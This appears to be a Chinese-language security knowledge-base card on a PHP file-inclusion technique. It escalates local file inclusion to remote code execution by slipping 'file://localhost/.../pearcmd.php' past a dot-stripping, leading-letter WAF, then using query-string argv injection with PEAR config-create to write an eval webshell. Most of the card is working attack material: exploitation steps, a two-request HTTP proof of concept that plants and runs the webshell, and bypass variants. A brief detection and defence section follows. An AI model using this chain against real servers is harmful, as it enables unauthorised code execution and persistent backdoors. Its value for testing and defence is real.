---
id: web-php-file-inclusion-pearcmd-file-wrapper-prefix-waf-bypass
title: 弱 WAF 去点+首字母校验下包含 pearcmd：file://localhost/ 路径 + 查询串 argv 注入 config-create 写 Webshell
type: scenario
domain: web
path: web/php/file-inclusion
technique: pearcmd-file-wrapper-prefix-waf-bypass
tags:
- php
- file-inclusion
- lfi
- rce
- pearcmd
- register-argc-argv
- file-wrapper
- waf-bypass
- webshell
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1034
  verified_at: '2026-12-10T09:10:42+08:00'
  notes: 已对照原文与全部 7 张图片核对：图06 弱 WAF 实例 POST /?+config-create+/<?=eval($_POST[2]);?>+/var/www/html/1.php，body 1=localhost/usr/local/lib/php/pearcmd.php，响应 Successfully created default configuration file；图07 源码 waf 为 str_replace 去点 + /^[a-z]+/ 且 include file:// 前缀，访问 /1.php 2=phpinfo() 执行（PHP 7.3.22）；图03-05 标准 pearcmd config-create 与 /etc/passwd LFI 证实。卡内无 sources/URL/作者/文章ID；路径 web/php/file-inclusion 合法；原文未给受影响版本区间（≤7.4 仅为环境典型值），未设 affected_versions。dedup 除自身外 top 候选为 related/new：与通用 pearcmd 卡 web-php-file-inclusion-pearcmd-argv-config-create-webshell 的差异确实在于 include file:// 前缀拼接 + 去点/首字母弱 WAF 绕过（localhost 主机名同时过两项检查），触发条件与 PoC 不同，dedup_review 成立。注意原文正文所写 file=/usr/local/... 与代码 $_POST[1] 不一致，卡片按图06 实际报文取 localhost 形式，与成功响应一致。未验证点：未实机复现。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-pearcmd-file-wrapper-prefix-waf-bypass/
draft: false
kb_aliases:
- file://localhost pearcmd 绕过
- 去点 首字母 WAF 绕过
- pearcmd WAF bypass
- include file:// 前缀拼接
- register_argc_argv config-create 绕过
---

## 一句话结论

当文件包含点写成 `include "file://".$_POST[1]`，且 WAF 只做 `str_replace(".", "")` 加 `/^[a-z]+/` 首字母检查时，提交 `1=localhost/usr/local/lib/php/pearcmd.php` 即可让最终路径变成 `file://localhost/usr/local/lib/php/pearcmd.php` 包含到 PEAR 入口（无点号、以字母开头，两个检查都通过）；再在同一请求查询串中用 `+` 分段传入 `config-create <PHP代码> <路径>`，即可把 Webshell 写入 Web 目录，LFI 升级为 RCE。

## 原理

- **file:// 包装器允许 host 为 localhost**：`file://localhost/usr/local/lib/php/pearcmd.php` 与 `file:///usr/local/lib/php/pearcmd.php` 指向同一本地文件；PHP 的 `include` 支持该 URL 形式（无需 allow_url_include，因为 file:// 属本地包装器）。
- **WAF 只看字符串形态**：检查函数先 `str_replace(".", "", $path)` 再去点，然后 `preg_match("/^[a-z]+/", $path)` 只要求以若干小写字母开头。`localhost/usr/local/lib/php/pearcmd.php` 不含点、以 `localhost` 开头，两个条件都满足；而最终被 include 的完整串是 `file://` + 原始 `$_POST[1]`，于是解析到本机 pearcmd.php。若直接传 `/usr/local/lib/php/pearcmd.php`，首字符为 `/`，无法通过 `/^[a-z]+/`；`127.0.0.1` 之类以数字开头同样不行；`localhost` 恰好绕开两项检查。
- **register_argc_argv 把查询串变成 argv**：`register_argc_argv=On` 时，PHP 在非 CLI SAPI 下把原始查询串按 `+` 切分填充 `$argv`。查询串以 `+` 开头时第一段为空串，作为被忽略的 `argv[0]`（脚本名位）；后续各段依次成为 `config-create`、写入内容、目标路径。若 LFI 参数放在查询串最前，则该段连同 `&` 一起进入 `argv[0]`，同样被当作脚本名忽略——这正是 "`file=...&+config-create+...`" 布局可行的原因。
- **config-create 只校验绝对路径**：PEAR 的 `config-create` 把第一个参数内容写入第二个参数路径，仅检查路径以 `/` 开头，不检查文件内容；因此写入 `<?=eval($_POST[2]);?>` 等内容可直接得到可执行 Webshell。

## 触发条件

- 存在可控制路径的文件包含，且包含点会拼接 `file://` 前缀（如 `include "file://".$_POST[1];`）。
- `register_argc_argv=On`（官方 `php:*` Docker 镜像常见默认）且目标存在 PEAR 入口（Docker 默认 `/usr/local/lib/php/pearcmd.php`）。
- Web 根或可包含目录可写。
- WAF/过滤只做"去点 + 首字母 [a-z]+"这类字符串级检查，未用 realpath/白名单，也不拦截 `pearcmd`、`config-create`、`+` 分隔的查询串。

## 利用步骤

1. 读取/推测过滤函数：确认包含点会前置 `file://`，过滤为去点加首字母检查。
2. 构造包含输入 `localhost/usr/local/lib/php/pearcmd.php`（无点、以字母开头），提交到 `$_POST[1]`。
3. 同一请求查询串用 `+` 分隔参数：`?+config-create+/<?=eval($_POST[2]);?>+/var/www/html/1.php`；首段为空（前导 `+`）或放 LFI 参数本身作为 `argv[0]`。
4. 响应出现 `CONFIGURATION (CHANNEL PEAR.PHP.NET)`/`Successfully created default configuration file` 即写入成功。
5. 直接访问写入的 `/1.php`（或经 LFI 包含）并以 `2=phpinfo();` 等 POST 参数执行任意 PHP 代码。

## PoC

```http
POST /?+config-create+/<?=eval($_POST[2]);?>+/var/www/html/1.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Content-Length: 41

1=localhost/usr/local/lib/php/pearcmd.php
```

```http
POST /1.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Content-Length: 12

2=phpinfo();
```

## 变体与关联

- 变体：若无 `file://` 前缀拼接、过滤仅允许 `.php` 后缀，可按标准布局 `?file=/usr/local/lib/php/pearcmd.php&+config-create+/<?=eval($_POST[1]);?>+/tmp/1.php`（LFI 参数位于 `argv[0]` 被忽略），见 [[web-php-file-inclusion-pearcmd-argv-config-create-webshell]]。
- 变体：`file://` 包装器不依赖 `allow_url_include`，双 off 仍可读/包含本地文件，见 [[web-php-file-inclusion-file-wrapper-local-read]]。
- 变体：WAF 若额外过滤 `localhost`，可尝试其它解析为本地文件的等价格式（空 host 的三斜杠形式需要输入以 `/` 开头，通常过不了首字母检查），或改走日志/会话/临时文件包含。
- 边界：`register_argc_argv=Off`、镜像移除 PEAR、目录不可写、Web 服务器规范化查询串（吞掉 `+`）时链条失效。

## 检测与防御

- 检测：请求 Body/参数中出现 `localhost/usr/local/lib/php/pearcmd.php`、`file://localhost`；查询串含 `+config-create+`、`%2bconfig-create`；响应体出现 PEAR 配置文本；Web 根目录突增 `.php` 文件后被立即访问。
- 防御：禁止用户输入进入 include（白名单 + realpath 边界校验）；`register_argc_argv=Off`；从镜像移除 PEAR/pearcmd.php；Web 目录不可写、上传目录禁执行；WAF 用规范化路径与真实解析校验，而非去点/前缀这类字符串检查，并拦截 `+config-create+` 特征。
